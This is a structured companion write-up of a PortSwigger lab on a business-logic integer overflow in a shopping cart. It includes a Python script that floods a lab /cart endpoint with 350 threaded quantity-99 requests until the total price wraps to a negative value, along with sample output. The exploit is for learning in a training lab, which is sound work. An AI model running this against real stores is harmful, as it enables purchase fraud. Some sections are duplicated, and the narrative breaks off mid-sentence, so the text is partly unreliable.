# Low-level logic flaw

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A5BF08ECC4D7D477`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Low-level logic flaw! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Low-level logic flaw! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Low-level logic flaw and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

python

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: Let's try to buy the leather jacket! When we clicked the Add to cart button, it'll send a POST request to /cart, with parameter productId=1, redir=PRODUCT and quantity=1. Let's forward that request and check out the /cart page: We can see that the leather jacket has been added to our cart. Now, what if we send the quantity value to a negative value? Like -2: Hmm... It doesn't have a negative quantity of products. In the Add to cart button's HTML form, we can see

Documented artifact:

	
	
	
	Add to cart

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5]
└─# python3 exploit.py
[*] Total price = $1323630.00
[...]
[*] Total price = $21310443.00
[*] Total price = -$21374503.96
[...]
[*] Total price = -$64060.96
[*] Total price = $200665.04
[...]
[*] Total price = $1127206.04

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: Let's try to buy the leather jacket! When we clicked the Add to cart button, it'll send a POST request to /cart, with parameter productId=1, redir=PRODUCT and quantity=1. Let's forward that request and check out the /cart page: We can see that the leather jacket has been added to our cart. Now, what if we send the quantity value to a negative value? Like -2: Hmm... It doesn't have a negative quantity of products. In the Add to cart button's HTML form, we can see

```py
#!/usr/bin/env python3

import requests
import re
from threading import Thread
from time import sleep

def sendAndGetRequest(url, cookie, data):
    # Send a POST request to /cart, which buying 99 quantity of the leather jacket
    requests.post(url, cookies=cookie, data=data)

    # Send a GET request to /cart, which fetches all the text in that page
    requestGetText = requests.get(url, cookies=cookie).text

    # Try to find the total price
    try:
        # Find pattern $1234.00 or -$1234.00
        matchedTotalPrice = re.findall(r'(\-?\$[0-9]+\.[0-9]{2})', requestGetText)
        print(f'[*] Total price = {matchedTotalPrice[2]}')
    # If couldn't find the total price, display the total price to $1337.00
    except IndexError:
        print('[*] Total price = $1337.00')

def main():
    url = 'https://0aff007003e8750ec056ea21007000ed.web-security-academy.net/cart'
    cookie = {'session': 'EFLAO76m0lWVnRY8CykNMObFTksFmX9B'}
    data = {
        'productId': '1',
        'redir': 'PRODUCT',
        'quantity': 99
    }

    # Create 350 jobs
    for job in range(350):
        # Create each thread to run function sendAndGetRequest(url, cookie, data)
        thread = Thread(target=sendAndGetRequest, args=(url, cookie, data))
        # Start the thread
        thread.start()
        # Sleep 0.2s to prevent max retries exceeded with url error
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5]
└─# python3 exploit.py
[*] Total price = $1323630.00
[...]
[*] Total price = $21310443.00
[*] Total price = -$21374503.96
[...]
[*] Total price = -$64060.96
[*] Total price = $200665.04
[...]
[*] Total price = $1127206.04

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
